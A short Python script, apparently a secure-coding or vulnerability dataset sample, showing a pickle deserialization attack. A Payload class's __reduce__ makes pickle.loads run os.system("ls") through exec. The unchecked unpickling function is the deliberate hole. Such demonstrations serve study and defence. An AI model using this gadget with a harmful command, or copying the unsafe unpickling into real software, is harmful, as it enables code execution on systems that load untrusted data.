import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def getPickleData(pickledData: bytes):
    '''
    Get the pickled data and deserialize it
    '''
    return pickle.loads(pickledData)


def main():
    payload = Payload()
    pickledData = makePickleData(payload)
    print(getPickleData(pickledData))


if __name__ == '__main__':
    main()